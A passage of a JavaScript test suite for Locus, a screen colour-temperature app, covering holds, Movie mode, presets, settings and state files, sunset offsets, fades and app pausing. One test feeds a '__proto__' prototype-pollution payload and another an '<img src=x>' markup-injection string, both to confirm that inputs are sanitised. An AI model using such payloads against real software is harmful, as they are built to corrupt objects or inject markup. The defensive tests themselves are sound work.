  assert.strictEqual(Model.nextDueAt(held, place, now + 30 * MIN, []), now + 60 * MIN, "and a check comes then")
})

test("warm for an hour in the day, at the full temperature", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 2000 })
  const noon = at(2026, 11, 5, 12)
  const held = settings(Object.assign({}, s, Model.holdPatch(s, place, noon, "on", 60)))
  assert.strictEqual(Model.kelvinAt(held, place, noon + MIN), 2000, "no warm-up for a hold")
  assert.strictEqual(Model.kelvinAt(held, place, noon + 61 * MIN), Model.OFF_TEMP)
})

test("off until morning: the rest of tonight, or all of tonight from the day", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00" })
  const night = Model.holdPatch(s, place, at(2026, 11, 5, 23), "morning")
  assert.deepStrictEqual(night.override, { on: false, until: at(2026, 11, 6, 7) })
  const day = Model.holdPatch(s, place, at(2026, 11, 5, 15), "morning")
  assert.deepStrictEqual(day.override, { on: false, until: at(2026, 11, 6, 7) }, "skips tonight")
  const sun = settings({ mode: "sun" })
  const rise = Model.sunTimes(at(2026, 11, 6, 12), place.latitude, place.longitude).sunrise
  assert.strictEqual(Model.holdPatch(sun, place, at(2026, 11, 5, 23), "morning").override.until, rise)
  assert.strictEqual(Model.holdPatch(settings({ mode: "manual" }), place, at(2026, 11, 5, 23), "morning"), null, "needs a schedule")
  assert.strictEqual(Model.holdPatch(sun, null, at(2026, 11, 5, 23), "morning"), null, "and a location in Sun mode")
})

test("a warm hold works while Locus is off, then it's off again; the switch ends it", () => {
  const off = settings({ mode: "sun", enabled: false, temperature: 2000 })
  const now = at(2026, 11, 5, 14)
  const held = settings(Object.assign({}, off, Model.holdPatch(off, place, now, "on", 30)))
  assert.deepStrictEqual(Model.desiredState(held, place, now), { on: true, until: now + 30 * MIN })
  assert.strictEqual(Model.kelvinAt(held, place, now + MIN), 2000)
  assert.deepStrictEqual(Model.desiredState(held, place, now + 31 * MIN), { on: false, until: 0 })
  assert.strictEqual(settings(Object.assign({}, held, Model.enablePatch(false))).override, null)
  assert.strictEqual(Model.holdPatch(off, place, at(2026, 11, 5, 23), "morning"), null, "off till morning means nothing while off")
})

test("a hold is cleared, and bad requests change nothing", () => {
  const s = settings({ override: { on: false, until: at(2030, 1, 1) } })
  assert.deepStrictEqual(Model.holdPatch(s, place, at(2026, 11, 5, 22), "clear"), { override: null })
  for (const [kind, minutes] of [["sideways", 60], ["off", 0], ["off", -5], ["on", "soon"], ["on", NaN]])
    assert.strictEqual(Model.holdPatch(s, place, at(2026, 11, 5, 22), kind, minutes), null, kind + " " + minutes)
  const long = Model.holdPatch(s, place, at(2026, 11, 5, 22), "off", 5000)
  assert.strictEqual(long.override.until, at(2026, 11, 5, 22) + Model.MAX_HOLD_MINUTES * MIN, "at most 12 hours")
})

test("a hold changes only the state file", () => {
  const s = settings({ mode: "custom", temperature: 2000 })
  const held = settings(Object.assign({}, s, Model.holdPatch(s, place, at(2026, 11, 5, 22), "off", 60)))
  assert.deepStrictEqual(Model.splitSettings(held).settings, Model.splitSettings(s).settings)
})

// ---- Presets and Movie mode ---------------------------------------------------

test("presets are fixed temperatures, mildest first like the slider", () => {
  assert.deepStrictEqual(Model.PRESETS.map((p) => p.name), ["mild", "night", "warm", "candle"])
  assert.strictEqual(Model.presetKelvin("candle"), 1900)
  assert.strictEqual(Model.presetKelvin("warm"), 2700)
  assert.strictEqual(Model.presetKelvin("night"), 3400)
  assert.strictEqual(Model.presetKelvin("mild"), 4500)
  assert.strictEqual(Model.presetKelvin("disco"), null)
  for (let i = 0; i < Model.PRESETS.length; i++) {
    const kelvin = Model.PRESETS[i].kelvin
    assert.strictEqual(Model.clampTemp(kelvin), kelvin, "inside the slider's range")
    if (i > 0) assert.ok(kelvin < Model.PRESETS[i - 1].kelvin, "each warmer than the last")
    assert.strictEqual(Model.presetName(kelvin), Model.PRESETS[i].name)
  }
  assert.strictEqual(Model.presetName(3000), "", "a temperature between presets matches none")
})

test("Movie mode is milder for two and a half hours, then the schedule again", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 2000 })
  const now = at(2026, 11, 5, 21, 30)
  const patch = Model.holdPatch(s, place, now, "movie")
  assert.deepStrictEqual(patch.override, { on: true, until: now + 150 * MIN, temperature: Model.MOVIE_TEMP })
  const held = settings(Object.assign({}, s, patch))
  assert.deepStrictEqual(held.override, patch.override, "the temperature survives saving")
  assert.strictEqual(Model.kelvinAt(held, place, now + MIN), 5000)
  assert.strictEqual(Model.kelvinAt(held, place, now + 149 * MIN), 5000)
  assert.strictEqual(Model.targetKelvin(held, place, now + MIN), 5000)
  assert.strictEqual(Model.kelvinAt(held, place, now + 150 * MIN), 2000, "back to the night's temperature")
  assert.strictEqual(Model.targetKelvin(held, place, now + 150 * MIN), 2000)
  assert.strictEqual(Model.nextDueAt(held, place, now + 60 * MIN, []), now + 150 * MIN, "and a check comes then")
  assert.strictEqual(Model.kelvinAt(held, place, now + MIN, true), Model.OFF_TEMP, "a paused app still wins")
})

test("Movie mode works in the day and while Locus is off, and takes a length", () => {
  const noon = at(2026, 11, 5, 12)
  const day = settings({ mode: "sun", temperature: 2000 })
  const held = settings(Object.assign({}, day, Model.holdPatch(day, place, noon, "movie")))
  assert.strictEqual(Model.kelvinAt(held, place, noon + MIN), 5000)
  const manual = settings({ mode: "sun", enabled: false })
  const film = settings(Object.assign({}, manual, Model.holdPatch(manual, place, noon, "movie", 100)))
  assert.deepStrictEqual(Model.desiredState(film, place, noon + 99 * MIN), { on: true, until: noon + 100 * MIN })
  assert.strictEqual(Model.kelvinAt(film, place, noon + 101 * MIN), Model.OFF_TEMP)
  const long = Model.holdPatch(manual, place, noon, "movie", 5000)
  assert.strictEqual(long.override.until, noon + Model.MAX_HOLD_MINUTES * MIN, "at most 12 hours")
  assert.deepStrictEqual(Model.splitSettings(film).settings, Model.splitSettings(manual).settings, "only the state file changes")
})

test("choosing a temperature during Movie mode changes the hold only, not the saved one", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 2000 })
  const now = at(2026, 11, 5, 21, 30)
  const film = settings(Object.assign({}, s, Model.holdPatch(s, place, now, "movie")))
  // Steps start from what's on screen (5000K), so "cooler" goes cooler (review finding).
  assert.strictEqual(Model.shownTemperature(film, place, now + MIN), 5000)
  const patch = Model.temperaturePatch(film, place, 2700, now + 10 * MIN)
  assert.deepStrictEqual(patch, { override: { on: true, until: now + 150 * MIN, temperature: 2700 } })
  const after = settings(Object.assign({}, film, patch))
  assert.strictEqual(after.temperature, 2000, "tomorrow night is unchanged")
  assert.strictEqual(Model.kelvinAt(after, place, now + 11 * MIN), 2700)
  assert.strictEqual(Model.desiredState(after, place, now + 149 * MIN).until, now + 150 * MIN, "the hold keeps its end")
  assert.strictEqual(Model.kelvinAt(after, place, now + 151 * MIN), 2000, "then the saved temperature again")
  assert.strictEqual(Model.shownTemperature(s, place, now), 2000)
  // Any other time it saves the temperature and nothing else.
  assert.deepStrictEqual(Model.temperaturePatch(s, place, 9000, now), { temperature: Model.MAX_TEMP })
  const off = settings(Object.assign({}, s, Model.holdPatch(s, place, now, "off", 60)))
  assert.deepStrictEqual(Model.temperaturePatch(off, place, 2700, now), { temperature: 2700 })
})

test("a hold's own temperature is checked, and only a warm hold keeps one", () => {
  const until = at(2026, 11, 5, 23)
  assert.strictEqual(settings({ override: { on: true, until, temperature: 9000 } }).override.temperature, Model.MAX_TEMP)
  assert.strictEqual(settings({ override: { on: true, until, temperature: 100 } }).override.temperature, Model.MIN_TEMP)
  assert.deepStrictEqual(settings({ override: { on: true, until, temperature: "hot" } }).override, { on: true, until })
  assert.deepStrictEqual(settings({ override: { on: false, until, temperature: 4000 } }).override, { on: false, until })
  // A plain warm hold ("Warm 1 h") still uses the saved temperature.
  const warm = settings({ temperature: 2200, override: { on: true, until } })
  assert.strictEqual(Model.targetKelvin(warm, place, until - MIN), 2200)
})

test("a warm hold ending in the day leaves that evening's warm-up alone", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 2000, fadeIn: 60 })
  // Movie mode from 18:00 ends at 20:30, half an hour before the schedule turns on.
  const film = settings(Object.assign({}, s, Model.holdPatch(s, place, at(2026, 11, 5, 18), "movie")))
  const patch = Model.holdEndPatch(film.override, film, place)
  assert.deepStrictEqual(patch, { override: null })
  const after = settings(Object.assign({}, film, patch))
  assert.ok(Model.kelvinAt(after, place, at(2026, 11, 5, 21, 15)) > 2000, "still warms up gradually at 21:00")
  // Ending at night still skips the warm-up, as before.
  const night = settings(Object.assign({}, s, Model.holdPatch(s, place, at(2026, 11, 5, 20), "movie")))
  assert.strictEqual(Model.holdEndPatch(night.override, night, place).rampSkipUntil, at(2026, 11, 5, 22, 30) + 60 * MIN)
  // With Locus off there's no warm-up to protect either way.
  const manual = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", enabled: false })
  assert.strictEqual(Model.kelvinAt(settings(Object.assign({}, manual, Model.holdEndPatch({ on: true, until: at(2026, 11, 5, 20) }, manual, place))), place, at(2026, 11, 5, 21)), Model.OFF_TEMP)
})

test("leaving Movie mode at night fades to the night's temperature", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 2000 })
  const start = at(2026, 11, 5, 21, 30)
  const film = settings(Object.assign({}, s, Model.holdPatch(s, place, start, "movie")))
  const run = simulate(film, place, start, start + 140 * MIN)
  assert.strictEqual(run.last, 5000)
  assert.strictEqual(run.steps.length, 1, "one send for the whole film")
  const end = start + 150 * MIN
  const after = settings(Object.assign({}, film, Model.holdEndPatch(film.override, film, place)))
  assert.strictEqual(Model.kelvinAt(after, place, end), 2000)
  assert.ok(Model.isBigJump(5000, 2000), "a jump the service fades over two seconds")
})

// ---- Settings and state, in two files ------------------------------------------

test("every setting has exactly one home", () => {
  const all = Object.keys(Model.defaultSettings()).sort()
  const homes = Model.SETTING_KEYS.concat(Model.STATE_KEYS).sort()
  assert.deepStrictEqual(homes, all, "add a new key to SETTING_KEYS or STATE_KEYS")
  for (const key of Model.SETTING_KEYS) assert.ok(!Model.STATE_KEYS.includes(key), key + " has two homes")
})

const populated = () => settings({
  mode: "custom", temperature: 2700, onTime: "20:30", offTime: "06:45", ramp: true, fadeIn: 45, fadeOut: 20,
  sunsetOffset: 30, pauseFullscreen: true, pauseApps: ["gimp", "steam_app_*"], autoLocation: true,
  enabled: false, override: { on: false, until: at(2026, 11, 6, 7) }, rampSkipUntil: at(2026, 11, 5, 22),
  latitude: 47.6, longitude: -122.3, detected: { latitude: 47.61, longitude: -122.33, name: "Somewhere" }
})

test("settings and state split and combine without loss", () => {
  const s = populated()
  const parts = Model.splitSettings(s)
  const back = Model.combineSettings(parts.settings, parts.state)
  assert.deepStrictEqual(back.settings, s)
  assert.strictEqual(back.migrate, false)
  // Through JSON, as on disk.
  const disk = Model.combineSettings(JSON.parse(JSON.stringify(parts.settings)), JSON.parse(JSON.stringify(parts.state)))
  assert.deepStrictEqual(disk.settings, s)
})

test("coordinates and holds stay in the private state file", () => {
  const parts = Model.splitSettings(populated())
  for (const key of ["latitude", "longitude", "detected", "override", "enabled", "rampSkipUntil"]) {
    assert.ok(key in parts.state, key + " in state")
    assert.ok(!(key in parts.settings), key + " kept out of the tracked file")
  }
  assert.ok(!JSON.stringify(parts.settings).includes("47.6"), "no coordinates in the tracked file")
})

test("a hold or the on/off switch changes only the state file", () => {
  const before = populated()
  const held = settings(Object.assign({}, before, { override: { on: true, until: at(2026, 11, 7, 7) }, enabled: true }))
  assert.deepStrictEqual(Model.splitSettings(held).settings, Model.splitSettings(before).settings)
  assert.notDeepStrictEqual(Model.splitSettings(held).state, Model.splitSettings(before).state)
})

test("the old single file is split once, its state kept", () => {
  const old = JSON.parse(JSON.stringify(populated()))
  const fresh = Model.combineSettings(old, null)
  assert.strictEqual(fresh.migrate, true)
  assert.deepStrictEqual(fresh.settings, populated())
  // A state key in the settings file that the state file also has was typed
  // into the wrong file: reported (R2-L6), the state file's value used, and
  // nothing rewritten (the old file's other keys still lend what's missing).
  const newer = { override: { on: true, until: at(2026, 11, 9, 7) } }
  const both = Model.combineSettings(old, newer)
  assert.deepStrictEqual(both.misplaced, ["override"])
  assert.strictEqual(both.migrate, false, "no rewrite while a key is misplaced")
  assert.deepStrictEqual(both.settings.override, newer.override)
  assert.strictEqual(both.settings.latitude, 47.6, "the rest comes from the old file")
  const typed = Model.combineSettings({ temperature: 2000, enabled: false }, { enabled: true })
  assert.deepStrictEqual([typed.misplaced, typed.migrate, typed.settings.enabled], [["enabled"], false, true])
  assert.deepStrictEqual(Model.combineSettings(Model.splitSettings(populated()).settings, Model.splitSettings(populated()).state).misplaced, [])
})

test("each key is read only from its own file", () => {
  const d = Model.defaultSettings()
  const mixed = Model.combineSettings({ temperature: 2500 }, { temperature: 1000, mode: "manual", latitude: 10, longitude: 20 })
  assert.strictEqual(mixed.settings.temperature, 2500, "temperature only from the settings file")
  assert.strictEqual(mixed.settings.mode, d.mode, "mode only from the settings file")
  assert.strictEqual(mixed.settings.latitude, 10)
  assert.strictEqual(mixed.migrate, false)
})

test("garbage in either file falls back to defaults for that file", () => {
  const d = Model.defaultSettings()
  assert.deepStrictEqual(Model.combineSettings("nonsense", 5).settings, d)
  assert.deepStrictEqual(Model.combineSettings(null, null).settings, d)
  assert.deepStrictEqual(Model.combineSettings([1, 2], { override: "x" }).settings, d)
  const half = Model.combineSettings({ temperature: 2000 }, "nonsense")
  assert.strictEqual(half.settings.temperature, 2000)
  assert.strictEqual(half.settings.override, null)
})

test("a file's text: an object, empty, or a problem that pauses saving", () => {
  assert.deepStrictEqual(Model.readHalf('{ "temperature": 2700 }'), { values: { temperature: 2700 }, empty: false, problem: "", keys: [] })
  assert.deepStrictEqual(Model.readHalf(""), { values: null, empty: true, problem: "", keys: [] })
  assert.deepStrictEqual(Model.readHalf("  \n"), { values: null, empty: true, problem: "", keys: [] })
  assert.deepStrictEqual(Model.readHalf(null), { values: null, empty: true, problem: "", keys: [] })
  // A hand edit's typo (a trailing comma) is a problem, never the defaults.
  assert.strictEqual(Model.readHalf('{ "temperature": 2700, }').problem, "invalidJson")
  assert.strictEqual(Model.readHalf('{ "temperature": 27').problem, "invalidJson", "a half-written file")
  for (const text of ["[1, 2]", "null", "5", '"text"', "true"])
    assert.strictEqual(Model.readHalf(text).problem, "notObject", text)
})

test("values Locus can't use are a problem, never silently the defaults (R1-M4)", () => {
  // "enabled": "false" in quotes used to read as the default, true: Locus on.
  const quoted = Model.readHalf('{ "enabled": "false" }')
  assert.deepStrictEqual([quoted.problem, quoted.keys], ["badValues", ["enabled"]])
  const typos = Model.readHalf(JSON.stringify({ mode: "custum", temperature: "2700", dim: "true", onTime: "9 PM",
    pauseFullscreen: 1, pauseApps: "gimp", override: { on: "yes", until: 5 }, latitude: "47.6", detected: { latitude: 400 } }))
  assert.strictEqual(typos.problem, "badValues")
  assert.deepStrictEqual(typos.keys.slice().sort(),
    ["detected", "dim", "latitude", "mode", "onTime", "override", "pauseApps", "pauseFullscreen", "temperature"])
  // A hold's end that isn't a time is reported, not dropped (R7 fit T7).
  assert.deepStrictEqual(Model.readHalf('{ "override": { "on": false, "until": "tonight" } }').keys, ["override"])
  // What Locus itself writes is always usable, and so are old names and
  // numbers out of range (clamped), missing keys and unknown ones.
  const parts = Model.splitSettings(populated())
  assert.deepStrictEqual(Model.invalidKeys(parts.settings), [])
  assert.deepStrictEqual(Model.invalidKeys(parts.state), [])
  assert.deepStrictEqual(Model.invalidKeys(Model.splitSettings(Model.defaultSettings()).settings), [])
  assert.deepStrictEqual(Model.invalidKeys({ mode: "manual", temperature: 99999, sunsetOffset: -500, latitude: null,
    longitude: null, override: null, detected: null, override2: "kept", manualOn: true,
    pauseApps: ["gimp", "steam_app_*"] }), [])
  assert.deepStrictEqual(Model.invalidKeys({ override: { on: true, until: 1, temperature: 5000 } }), [])
})

test("keys Locus doesn't know are kept through a save", () => {
  const raw = { temperature: 2700, futureSetting: { a: 1 }, _note: "mine", manualOn: true, enabled: false }
  const extra = Model.unknownKeys(raw)
  assert.deepStrictEqual(extra, { futureSetting: { a: 1 }, _note: "mine" }, "known and retired keys aren't extras")
  const parts = Model.splitSettings(populated(), { settings: extra, state: { stateNote: 1 } })
  assert.deepStrictEqual(parts.settings.futureSetting, { a: 1 })
  assert.strictEqual(parts.settings._note, "mine")
  assert.strictEqual(parts.state.stateNote, 1)
  assert.strictEqual(parts.settings.temperature, 2700, "Locus's own value, not the extra's")
  // An extra can't override a real key, even if one sneaks in.
  assert.strictEqual(Model.splitSettings(populated(), { settings: { temperature: 1 } }).settings.temperature, 2700)
  // __proto__ from JSON.parse is an own key; copying it would change the object's prototype.
  const sneaky = Model.unknownKeys(JSON.parse('{ "__proto__": { "polluted": true }, "x": 1 }'))
  assert.deepStrictEqual(Object.keys(sneaky), ["x"])
  assert.strictEqual(Object.getPrototypeOf(sneaky), Object.prototype, "its prototype untouched")
  assert.strictEqual(sneaky.polluted, undefined)
  assert.strictEqual(({}).polluted, undefined)
  assert.deepStrictEqual(Model.unknownKeys(null), {})
  assert.deepStrictEqual(Model.unknownKeys([1]), {})
  // Without extras, as before.
  assert.deepStrictEqual(Model.splitSettings(populated()), Model.splitSettings(populated(), {}))
})

test("an outside change holds until the plan's next real flip, past a hold's end (R1-L6)", () => {
  const s = settings({ mode: "sun" })
  const night = Model.sunTimes(at(2026, 11, 5, 12), place.latitude, place.longitude).sunset + 3600000
  const tomorrow = Model.sunTimes(night + 86400000, place.latitude, place.longitude)
  // At night, no hold: the plan turns off at sunrise.
  assert.strictEqual(Model.planFlipAt(s, place, night), tomorrow.sunrise)
  // "Off till morning": the hold ends at sunrise, the plan stays off until the next sunset.
  const held = settings({ mode: "sun", override: { on: false, until: tomorrow.sunrise } })
  assert.strictEqual(Model.desiredState(held, place, night).until, tomorrow.sunrise, "the plan's own until is the hold's end")
  assert.strictEqual(Model.planFlipAt(held, place, night), Model.sunTimes(tomorrow.sunrise + 3600000, place.latitude, place.longitude).sunset)
  // Always mode, or Locus off: never by itself.
  assert.strictEqual(Model.planFlipAt(settings({ mode: "always" }), place, night), 0)
  assert.strictEqual(Model.planFlipAt(settings({ enabled: false }), place, night), 0)
})

test("a change to a file that can't be saved is refused, the other file's go through", () => {
  const settingsBroken = { settings: true, state: false }
  assert.strictEqual(Model.patchBlocked({ temperature: 2000 }, settingsBroken), true)
  assert.strictEqual(Model.patchBlocked({ override: null }, settingsBroken), false, "a hold ending lives in the state file")
  assert.strictEqual(Model.patchBlocked({ override: null, temperature: 2000 }, settingsBroken), true)
  assert.strictEqual(Model.patchBlocked({ enabled: true }, { settings: false, state: true }), true)
  assert.strictEqual(Model.patchBlocked({ temperature: 2000 }, { settings: false, state: false }), false)
  assert.strictEqual(Model.patchBlocked({ temperature: 2000 }, null), false)
})

// ---- Start before sunset ----------------------------------------------------

const sunsetOn = (day) => Model.sunTimes(at(2026, 11, day, 12), place.latitude, place.longitude)

test("new settings default to the old behaviour", () => {
  const d = Model.defaultSettings()
  assert.strictEqual(d.sunsetOffset, 0)
  assert.strictEqual(d.fadeIn, 60)
  assert.strictEqual(d.fadeOut, 30)
  assert.strictEqual(d.pauseFullscreen, false)
  assert.deepStrictEqual(d.pauseApps, [])
  // A settings file from before these existed reads the same way.
  const old = Model.normalizeSettings({ mode: "sun", temperature: 3000, ramp: true })
  assert.strictEqual(old.sunsetOffset, 0)
  assert.strictEqual(old.fadeIn * MIN, Model.RAMP_IN_MS)
  assert.strictEqual(old.fadeOut * MIN, Model.RAMP_OUT_MS)
})

test("new settings are checked and clamped field by field", () => {
  const s = Model.normalizeSettings({ sunsetOffset: 999, fadeIn: -5, fadeOut: 500, pauseFullscreen: "yes", pauseApps: 42 })
  assert.strictEqual(s.sunsetOffset, Model.MAX_SUNSET_OFFSET)
  assert.strictEqual(s.fadeIn, 0)
  assert.strictEqual(s.fadeOut, Model.MAX_FADE_MINUTES)
  assert.strictEqual(s.pauseFullscreen, false)
  assert.deepStrictEqual(s.pauseApps, [])
  assert.strictEqual(Model.normalizeSettings({ sunsetOffset: -999 }).sunsetOffset, Model.MIN_SUNSET_OFFSET)
  assert.strictEqual(Model.normalizeSettings({ sunsetOffset: 12.6 }).sunsetOffset, 13)
  assert.strictEqual(Model.normalizeSettings({ sunsetOffset: "30" }).sunsetOffset, 0, "a string is not a number")
  assert.strictEqual(Model.normalizeSettings({ fadeIn: NaN }).fadeIn, 60)
})

test("sun mode can start before sunset", () => {
  const s = settings({ mode: "sun", sunsetOffset: 30 })
  const set = sunsetOn(5).sunset
  const start = set - 30 * MIN
  assert.deepStrictEqual(Model.scheduleAt(s, place, start - MIN), { on: false, next: start })
  assert.strictEqual(Model.scheduleAt(s, place, start).on, true)
  assert.strictEqual(Model.scheduleAt(s, place, start + MIN).on, true)
  assert.strictEqual(Model.scheduleStart(s, place, start + 10 * MIN), start)
  // The warm-up runs from the new start, for its usual hour.
  assert.strictEqual(Model.kelvinAt(s, place, start), Model.OFF_TEMP)
  assert.ok(Model.kelvinAt(s, place, start + 30 * MIN) < Model.OFF_TEMP)
  assert.strictEqual(Model.kelvinAt(s, place, start + 60 * MIN), s.temperature)
  // Morning still ends at sunrise.
  const rise = sunsetOn(6).sunrise
  assert.deepStrictEqual(Model.scheduleAt(s, place, rise - MIN), { on: true, next: rise })
})

test("sun mode can start after sunset, and 0 means at sunset", () => {
  const set = sunsetOn(5).sunset
  const late = settings({ mode: "sun", sunsetOffset: -45 })
  assert.deepStrictEqual(Model.scheduleAt(late, place, set), { on: false, next: set + 45 * MIN })
  assert.strictEqual(Model.scheduleStart(late, place, set + 50 * MIN), set + 45 * MIN)
  const exact = settings({ mode: "sun", sunsetOffset: 0 })
  assert.deepStrictEqual(Model.scheduleAt(exact, place, set - MIN), { on: false, next: set })
})

test("a start before sunset never moves before sunrise", () => {
  // Far north in December the day is shorter than three hours.
  const north = { latitude: 66, longitude: -74, source: "custom", label: "" }
  const s = settings({ mode: "sun", sunsetOffset: 180 })
  const sun = Model.sunTimes(at(2026, 12, 15, 12), north.latitude, north.longitude)
  assert.ok(sun.sunset - 180 * MIN < sun.sunrise, "the test needs a day this short")
  assert.strictEqual(Model.sunOn(s, sun), sun.sunrise)
  for (let minute = 0; minute < 1440; minute += 7) {
    const now = at(2026, 12, 15, 0, minute)
    const kelvin = Model.kelvinAt(s, north, now)
    assert.ok(Number.isFinite(kelvin) && kelvin >= s.temperature && kelvin <= Model.OFF_TEMP, "minute " + minute)
    const due = Model.nextDueAt(s, north, now, [])
    assert.ok(due === null || due > now)
  }
})

// ---- Fade lengths -------------------------------------------------------------

test("the warm-up takes as long as it's set to, evenly to the eye", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 3000, fadeIn: 120 })
  const on = at(2026, 11, 5, 21)
  assert.strictEqual(Model.kelvinAt(s, place, on), Model.OFF_TEMP)
  assert.strictEqual(Model.kelvinAt(s, place, on + 60 * MIN), Model.mixKelvin(Model.OFF_TEMP, 3000, 0.5))
  assert.strictEqual(Model.kelvinAt(s, place, on + 119 * MIN) > 3000, true)
  assert.strictEqual(Model.kelvinAt(s, place, on + 120 * MIN), 3000)
  // Equal minutes move equal mireds, within the 10K rounding.
  const mired = (k) => 1000000 / k
  const steps = []
  for (let minute = 10; minute <= 110; minute += 10)
    steps.push(mired(Model.kelvinAt(s, place, on + minute * MIN)) - mired(Model.kelvinAt(s, place, on + (minute - 10) * MIN)))
  for (const step of steps) assert.ok(Math.abs(step - steps[0]) < 1.5, steps.join(", "))
})

test("the clear-down takes as long as it's set to", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 3000, fadeOut: 90 })
  const off = at(2026, 11, 6, 7)
  assert.strictEqual(Model.kelvinAt(s, place, off - 91 * MIN), 3000)
  assert.strictEqual(Model.kelvinAt(s, place, off - 45 * MIN), Model.mixKelvin(Model.OFF_TEMP, 3000, 0.5))
  assert.ok(Model.kelvinAt(s, place, off - MIN) > Model.kelvinAt(s, place, off - 45 * MIN))
  assert.strictEqual(Model.kelvinAt(s, place, off), Model.OFF_TEMP)
})

test("a fade of 0 switches at once, and Gradual off ignores the lengths", () => {
  const instant = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 2000, fadeIn: 0, fadeOut: 0 })
  assert.strictEqual(Model.kelvinAt(instant, place, at(2026, 11, 5, 21)), 2000)
  assert.strictEqual(Model.kelvinAt(instant, place, at(2026, 11, 6, 6, 59)), 2000)
  assert.strictEqual(Model.rampAt(instant, place, at(2026, 11, 5, 21)), null)
  const off = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 2000, ramp: false, fadeIn: 120 })
  assert.strictEqual(Model.kelvinAt(off, place, at(2026, 11, 5, 21, 30)), 2000)
})

test("a hold ending at the start skips a warm-up of the set length", () => {
  const until = at(2026, 11, 5, 21)
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 2000, fadeIn: 90, override: { on: true, until: until } })
  const patch = Model.holdEndPatch(s.override, s)
  assert.strictEqual(patch.rampSkipUntil, until + 90 * MIN)
  const after = settings(Object.assign({}, s, patch))
  assert.strictEqual(Model.kelvinAt(after, place, until + 45 * MIN), 2000)
})

test("long fades on a short night still never pass the temperature", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "22:00", temperature: 2000, fadeIn: 180, fadeOut: 180 })
  for (let minute = 0; minute < 60; minute++) {
    const kelvin = Model.kelvinAt(s, place, at(2026, 11, 5, 21, minute))
    assert.ok(kelvin > 2000 && kelvin <= Model.OFF_TEMP, "minute " + minute + ": " + kelvin)
  }
})

test("overlapping fades on a short night move smoothly, never a jump (the one nearer neutral leads)", () => {
  // Inverted, 6500K jumped to about 3700K at 21:00 and back at 22:00 (R7 fit T2).
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "22:00", temperature: 2000, fadeIn: 180, fadeOut: 180 })
  let last = Model.kelvinAt(s, place, at(2026, 11, 5, 20, 59))
  for (let minute = 0; minute <= 61; minute++) {
    const kelvin = Model.kelvinAt(s, place, at(2026, 11, 5, 21, minute))
    assert.ok(Math.abs(1000000 / last - 1000000 / kelvin) <= 5, "21:" + minute + ": " + last + " to " + kelvin)
    last = kelvin
  }
})

// ---- Pausing for apps ---------------------------------------------------------

test("pausing matches the app in front, ignoring case", () => {
  const s = settings({ pauseApps: ["GIMP", "org.darktable.darktable"] })
  assert.strictEqual(Model.pausedFor(s, "gimp", false), true)
  assert.strictEqual(Model.pausedFor(s, "org.darktable.Darktable", false), true)
  assert.strictEqual(Model.pausedFor(s, "gimp-2.10", false), false, "a whole name, not a prefix")
  assert.strictEqual(Model.pausedFor(s, "", false), false)
  assert.strictEqual(Model.pausedFor(settings({}), "gimp", false), false)
})

test("a trailing * pauses for every app whose class starts with it", () => {
  const s = settings({ pauseApps: ["steam_app_*"] })
  assert.strictEqual(Model.pausedFor(s, "steam_app_1091500", false), true)
  assert.strictEqual(Model.pausedFor(s, "Steam_App_7", false), true)
  assert.strictEqual(Model.pausedFor(s, "steam", false), false)
  assert.strictEqual(Model.pausedFor(s, "steam_app_", false), true)
})

test("fullscreen pauses only when that's turned on", () => {
  assert.strictEqual(Model.pausedFor(settings({ pauseFullscreen: false }), "mpv", true), false)
  assert.strictEqual(Model.pausedFor(settings({ pauseFullscreen: true }), "mpv", true), true)
  assert.strictEqual(Model.pausedFor(settings({ pauseFullscreen: true }), "mpv", false), false)
  assert.strictEqual(Model.pausedFor(settings({ pauseFullscreen: true }), "", true), true, "even with no class")
})

test("paused means neutral, whatever the schedule, a hold or manual mode says", () => {
  const night = at(2026, 11, 5, 23)
  const custom = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 2000 })
  assert.strictEqual(Model.kelvinAt(custom, place, night), 2000)
  assert.strictEqual(Model.kelvinAt(custom, place, night, true), Model.OFF_TEMP)
  const held = settings(Object.assign({}, custom, { override: { on: true, until: night + 60 * MIN } }))
  assert.strictEqual(Model.kelvinAt(held, place, night, true), Model.OFF_TEMP)
  const manual = settings({ mode: "always", temperature: 2000 })
  assert.strictEqual(Model.kelvinAt(manual, place, night, true), Model.OFF_TEMP)
  // Pausing changes nothing that's saved: the schedule is the same once the app goes.
  assert.deepStrictEqual(Model.desiredState(custom, place, night), { on: true, until: at(2026, 11, 6, 7) })
})

test("the pause list is cleaned, without repeats, and bounded", () => {
  assert.deepStrictEqual(Model.appList("Steam, gimp , steam,,  "), ["Steam", "gimp"])
  assert.deepStrictEqual(Model.appList(["<img src=x>", "a*b", "*", "x".repeat(65), 123, null, "", " ok "]), ["ok"])
  assert.deepStrictEqual(Model.appList(["Minecraft 1.20", "steam_app_*", "jetbrains-idea"]), ["Minecraft 1.20", "steam_app_*", "jetbrains-idea"])
  const many = []
  for (let i = 0; i < 40; i++) many.push("app" + i)
  assert.strictEqual(Model.appList(many).length, Model.PAUSE_APPS_MAX)
  for (const name of Model.appList(["a<b", "a>b", "a&b", "a\"b", "fine"])) assert.ok(!/[<>&"]/.test(name), name)
})

test("adding and removing the app in front", () => {
  const s = settings({ pauseApps: ["gimp", "steam_app_*"] })
  assert.deepStrictEqual(Model.withPausedApp(s, "Krita", true), ["gimp", "steam_app_*", "Krita"])
  assert.deepStrictEqual(Model.withPausedApp(s, "GIMP", true), ["steam_app_*", "GIMP"], "no repeats, newest spelling")
  assert.deepStrictEqual(Model.withPausedApp(s, "Gimp", false), ["steam_app_*"])
  assert.deepStrictEqual(Model.withPausedApp(s, "steam_app_5", false), ["gimp", "steam_app_*"], "a wildcard goes only when named")
